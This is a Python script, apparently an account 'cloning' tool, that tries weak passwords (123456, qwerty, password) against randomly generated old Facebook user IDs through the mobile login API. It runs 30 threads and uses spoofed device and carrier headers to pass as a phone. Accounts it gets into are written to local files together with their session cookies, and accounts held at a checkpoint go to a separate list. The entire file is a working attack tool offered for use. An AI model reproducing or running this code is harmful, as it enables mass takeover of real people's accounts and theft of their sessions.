import random, sys, uuid, time, requests, os
from concurrent.futures import ThreadPoolExecutor

loop=0;oks=[];cps=[]
r = "\x1b[1;31m";g = "\x1b[1;32m";b = "\x1b[1;34m";p = "\x1b[1;35m";m = "\x1b[1;36m";w = "\x1b[1;37m"

# Operator MCC+MNC
OPERATOR_CODES = {
    "ID": [("51010", "51010"), ("51011", "51011"), ("51089", "51089")],
    "BD": [("47001", "47001"), ("47003", "47003"), ("47004", "47004")],
    "IN": [("40490", "40490"), ("405840", "405840"), ("40449", "40449")],
    "PK": [("41001", "41001"), ("41006", "41006"), ("41007", "41007")],
    "BR": [("72402", "72402"), ("72405", "72405"), ("72406", "72406")],
    "US": [("310260", "310260"), ("310410", "310410"), ("311480", "311480")]
}

LOCALE = {
    "ID": "id_ID",
    "BD": "bn_BD",
    "IN": "hi_IN",
    "PK": "ur_PK",
    "BR": "pt_BR",
    "US": "en_US"
}

DEVICES = {
    "ID": ["vivo 1904", "OPPO CPH2185", "Xiaomi Redmi Note 11"],
    "BD": ["Samsung SM-A125F", "Xiaomi Redmi 9A", "Realme RMX3231"],
    "IN": ["Redmi Note 10", "Realme RMX3085", "Samsung SM-M326B"],
    "PH": ["OPPO A57", "Realme C35", "Vivo Y16"],
    "PK": ["Infinix Hot 12", "Tecno Spark 8C", "Samsung Galaxy A12"],
    "NG": ["Tecno Camon 17", "Infinix Note 10", "itel S16"],
    "BR": ["Motorola Moto G31", "Samsung Galaxy A32", "Xiaomi Redmi Note 10"],
    "US": ["iPhone 13 Pro", "Samsung Galaxy S21", "Google Pixel 6"]
}

def android_useragent(country="ID"):
    android_versions = ["10", "11", "12", "13"]
    chrome_versions = ["124.0.0.0", "125.0.6422.60", "126.0.6478.54"]
    device = random.choice(DEVICES.get(country, ["Pixel 6"]))
    return (
        f"Mozilla/5.0 (Linux; Android {random.choice(android_versions)}; {device}) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) "
        f"Chrome/{random.choice(chrome_versions)} Mobile Safari/537.36"
    )

def windows():
    best_build = random.randint(2000, 6000)
    patch = random.randint(100, 200)
    version = random.choice(["10","11"])
    model = random.choice([
        "Safari 537.36",
        f"Safari 537.36 Edg/95.0.{best_build}.44",
        f"Safari 537.36 OPR/84.0.{best_build}.19",
        f"Safari 537.36 Avira/{patch}.0.0.0"
    ])
    return (f"Mozilla/5.0 (Windows NT {version}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{best_build}.{patch} {model}")
    
def login(uid):
    global loop, oks, cps
    session = requests.session()
    try:
        country = random.choice(list(OPERATOR_CODES.keys()))
        sys.stdout.write(
            f"\r\r[Try-{country}] {uid} [{loop}] [OK:{len(oks)} CP:{len(cps)}]"
        )
        sys.stdout.flush()
        ua = android_useragent(country);ua=windows()
        net_hni, sim_hni = random.choice(OPERATOR_CODES.get(country, OPERATOR_CODES["ID"]))
        conn_type = random.choice(["MOBILE.LTE", "MOBILE.HSPA", "MOBILE.HSPAP", "wifi"])
        conn_token = uuid.uuid4().hex
        for pw in ("123456", "qwerty", "password"):
            data = {
                "adid": str(uuid.uuid4()),
                "format": "json",
                "device_id": str(uuid.uuid4()),
                "cpl": "true",
                "family_device_id": str(uuid.uuid4()),
                "credentials_type": "device_based_login_password",
                "error_detail_type": "button_with_disabled",
                "source": "device_based_login",
                "email": str(uid),
                "password": str(pw),
                "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
                "generate_session_cookies": "1",
                "advertiser_id": str(uuid.uuid4()),
                "currently_logged_in_userid": "0",
                "locale": LOCALE.get(country, "en_US"),
                "client_country_code": country,
                "method": "auth.login",
                "fb_api_req_friendly_name": "authenticate",
                "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
                "api_key": "882a8490361da98702bf97a021ddc14d"
            }
            head = {
                "User-Agent": ua,
                "Content-Type": "application/x-www-form-urlencoded",
                "Host": "b-graph.facebook.com",
                "X-FB-Net-HNI": net_hni,
                "X-FB-SIM-HNI": sim_hni,
                "X-FB-Connection-Type": conn_type,
                "X-Tigon-Is-Retry": "False",
                "X-FB-HTTP-Engine": "Liger",
                "X-FB-Client-IP": "True",
                "X-FB-Server-Cluster": "True",
                "X-FB-Friendly-Name": "authenticate",
                "X-FB-Request-Analytics-Tags": "graphservice",
                "x-fb-session-id": f"nid={uuid.uuid4().hex};pid=Main;tid={random.randint(10,99)};nc=1;fc=0;bc=0;cid={uuid.uuid4().hex}",
                "x-fb-device-group": str(random.randint(2000,6000)),
                "x-fb-connection-token": conn_token,
                "Accept-Encoding": "gzip, deflate",
                "Connection": "keep-alive"
            }
            url = "https://b-graph.facebook.com/auth/login"
            res = session.post(url, data=data, headers=head, allow_redirects=False).json()
            if "session_key" in res:
                cookie = ";".join(
                    f"{i['name']}={i['value']}"
                    for i in res.get("session_cookies", [])
                )
                print(f"\r\rOK : {uid}|{pw}\n{cookie}\n")
                with open(f"/sdcard/STOK/{country}-OK.txt", "a") as f:
                    f.write(f"{uid}|{pw}|{cookie}\n")
                oks.append(uid)
                break
            elif "error" in res and "Please Confirm Email" in str(res):
                print(f"\r[CP-{country}] {uid} | {pw}")
                with open(f"/sdcard/STOK/{country}-CP.txt", "a") as f:
                    f.write(f"{uid}|{pw}\n")
                cps.append(uid)
                break
            else:
                continue
        loop += 1
    except Exception:
        time.sleep(30)


def main():
	os.system("clear");print(f"""{w}
                                
                                
     .                          
   .'|           _.._  .--./)   
 .'  |         .' .._|/.''\\    
<    |         | '   | |  | |   
 |   | ____  __| |__  \`-' /    
 |   | \ .' |__   __| /("'`     
 |   |/  .     | |    \ '---.   
 |    /\  \    | |     /'""'.\  
 |   |  \  \   | |    ||     || 
 '    \  \  \  | |    \'. __//  
'------'  '---'|_|     `'---'   
                                        
                                        """);print(f"{w}="*43);print(f"{w}Author : K F G.\nCloning UID Facebook 2005-2009");print(f"{w}="*43);print(f"{w}1. 2005-2007 || 2. 2009-2010  || 3. Exit")
	choice = input(f"{w}Select : ");limit = "99999"
	if choice in ["1","01"]:uids = [str(random.choice(["1","2","3","4","5","6","7","8","9"]))+str(random.randint(111111, 999999)) for _ in range(int(limit))]
	elif choice in ["2","02"]:uids = [str(random.choice(["1","2","3","4","5","6","7","8","9"]))+str(random.randint(1111111, 9999999)) for _ in range(int(limit))]
	elif choice in ["3","03"]:print("{w}Exite Program");os.system("exit")
	else:print(f"{w} Invalid Correctly");time.sleep(2);main()
	print(f"{w}="*43)
	with ThreadPoolExecutor(max_workers=30) as executor:
		for uid in uids:
			executor.submit(login,uid)

main()
